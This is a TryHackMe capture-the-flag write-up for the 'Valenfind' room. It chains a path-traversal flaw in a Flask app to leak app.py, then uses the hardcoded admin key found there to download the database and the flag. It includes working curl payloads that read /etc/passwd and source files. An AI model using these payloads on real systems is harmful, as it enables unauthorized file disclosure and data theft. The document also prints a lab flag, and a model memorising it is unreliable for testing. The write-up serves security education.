---
tags:
  - CTF
  - TryHackMe
  - writeup
  - lfi
  - path-traversal
  - source-code-disclosure
  - hardcoded-credentials
  - api-key
  - flask
  - werkzeug
  - web
difficulty: Medium
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{v1be_c0ding_1s_n0t_my_cup_0f_t3a}"
---

# Valenfind — TryHackMe

---

## Summary

Medium-difficulty room from the "Love at First Breach 2026" event satirizing "vibe coding" (AI-generated code without security review). A Flask dating app on port 5000 has a dynamic layout fetching endpoint (`/api/fetch_layout?layout=`) with an explicitly commented LFI vulnerability in the JavaScript source. Exploiting the LFI to read `/opt/Valenfind/app.py` reveals the application source code containing a hardcoded admin API key and a hidden database export endpoint (`/api/admin/export_db`). Authenticating to the export endpoint with the leaked key via `X-Valentine-Token` header downloads the database containing the flag.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{v1be_c0ding_1s_n0t_my_cup_0f_t3a}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh     OpenSSH
5000/tcp open  upnp    Werkzeug/3.0.1 Python/3.12.3
```

Flask application on port 5000. Register an account, complete profile, and browse the dashboard.

### JavaScript Source Code Review

On `/profile/cupid`, inspect the page source. A JavaScript function contains a developer comment explicitly labeling the vulnerability:

```javascript
function loadTheme(layoutName) {
    // Feature: Dynamic Layout Fetching
    // Vulnerability: 'layout' parameter allows LFI
    fetch(`/api/fetch_layout?layout=${layoutName}`)
        .then(r => r.text())
        .then(html => { ... });
}
```

> [!warning] **The Developer Commented the Vulnerability Into the Code**
> This is what "vibe coding" produces. The AI-generated code included a comment literally labeling the vulnerability. In real-world code reviews, look for comments like `// TODO: fix security`, `// HACK`, or `// VULNERABILITY` left by developers (or their AI assistants) who identified but never fixed issues.

---

## Step 1 — Confirming LFI

```bash
curl "http://<TARGET_IP>:5000/api/fetch_layout?layout=../../../../../etc/passwd"
```

Returns the contents of `/etc/passwd`, confirming path traversal with no input sanitization.

---

## Step 2 — Source Code Exfiltration via LFI

Error messages from invalid requests leak the application path: `/opt/Valenfind/templates/components/`

Read the main application file:

```bash
curl "http://<TARGET_IP>:5000/api/fetch_layout?layout=/opt/Valenfind/app.py"
```

Alternative using `/proc/self/cmdline` to discover the path dynamically:

```bash
curl "http://<TARGET_IP>:5000/api/fetch_layout?layout=../../../../../proc/self/cmdline"
# Reveals: python3 /opt/Valenfind/app.py
```

### Analyzing app.py

The leaked source code reveals:

**Hardcoded admin API key:**
```python
ADMIN_API_KEY = "CUPID_MASTER_KEY_2024_XOXO"
```

**Hidden admin endpoint:**
```python
@app.route('/api/admin/export_db')
def export_db():
    auth_header = request.headers.get('X-Valentine-Token')
    if auth_header == ADMIN_API_KEY:
        return send_file(DATABASE, as_attachment=True)
```

> [!tip] **LFI → Source Code → Hardcoded Secrets is a Common Chain**
> When you have LFI on a Flask/Python app, always read `app.py`, `config.py`, `.env`, and `requirements.txt`. Hardcoded API keys, database credentials, and secret keys are frequently embedded directly in the source.

---

## Step 3 — Database Exfiltration via Admin API

```bash
curl -X GET "http://<TARGET_IP>:5000/api/admin/export_db" \
    -H "X-Valentine-Token: CUPID_MASTER_KEY_2024_XOXO" \
    --output valenfind.db
```

Open the SQLite database and extract the flag:

```bash
sqlite3 valenfind.db
sqlite> .tables
sqlite> SELECT * FROM flags;
# or search all tables for THM{
```

**Flag:** `THM{v1be_c0ding_1s_n0t_my_cup_0f_t3a}`

---

## Attack Chain Summary

```
Port 5000 Flask app → register account → browse profiles
  → JavaScript source reveals LFI comment on /api/fetch_layout
  → LFI: ?layout=../../../../../etc/passwd (confirmed)
  → LFI: ?layout=/opt/Valenfind/app.py (source code exfiltration)
  → app.py reveals hardcoded ADMIN_API_KEY + hidden /api/admin/export_db
  → curl with X-Valentine-Token header → database download
  → Flag in database
```

---

## Key Concepts

**LFI to Source Code Disclosure**

Local File Inclusion becomes significantly more dangerous when it can read application source code. On Flask/Python apps, reading `app.py` typically reveals: route definitions (hidden endpoints), authentication logic, database connection strings, API keys, and secret keys used for session signing. The attack chain LFI → source code → credential extraction → privileged access is one of the most common web exploitation patterns.

**Hardcoded Credentials in Source Code**

Embedding API keys, passwords, and secrets directly in source code is OWASP A07:2021 (Identification and Authentication Failures). Secrets should be stored in environment variables, secret management systems (HashiCorp Vault, AWS Secrets Manager), or at minimum `.env` files excluded from version control. When source code is leaked (via LFI, git exposure, backup files), hardcoded secrets provide immediate access to protected functionality.

**"Vibe Coding" and Security Debt**

The flag itself is commentary: "vibe coding is not my cup of tea." AI-generated code that isn't reviewed for security produces exactly these vulnerabilities: no input validation on file paths, hardcoded secrets, hidden admin endpoints relying on security through obscurity, and helpful comments that label vulnerabilities for attackers. The room demonstrates why human security review of AI-generated code is non-negotiable.

---

## Lessons Learned

1. **Always read JavaScript source on dynamic web apps.** The LFI vulnerability was documented in a JavaScript comment. Client-side code frequently reveals API endpoints, parameter names, and even vulnerability annotations left by developers.

2. **LFI + Flask = read app.py immediately.** On any Python web application, the main application file contains the complete route map, authentication logic, and often hardcoded secrets. `/proc/self/cmdline` reveals the exact file path if error messages don't.

3. **Hidden API endpoints are not security.** `/api/admin/export_db` was undocumented but trivially discoverable through source code. Security through obscurity fails the moment the source is leaked, which is exactly what LFI enables.

4. **AI-generated code requires the same (or more) security review as human-written code.** LLMs optimize for functionality, not security. They produce code that works but frequently includes input validation gaps, hardcoded secrets, and insecure defaults. Every line of AI-generated code should be reviewed as if it were written by a junior developer.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| Browser DevTools | JavaScript source code inspection |
| `curl` | LFI exploitation, source code retrieval, database export |
| Burp Suite | Request interception and modification |
| `sqlite3` | Database analysis and flag extraction |

---

*TryHackMe — Valenfind | Pwned*
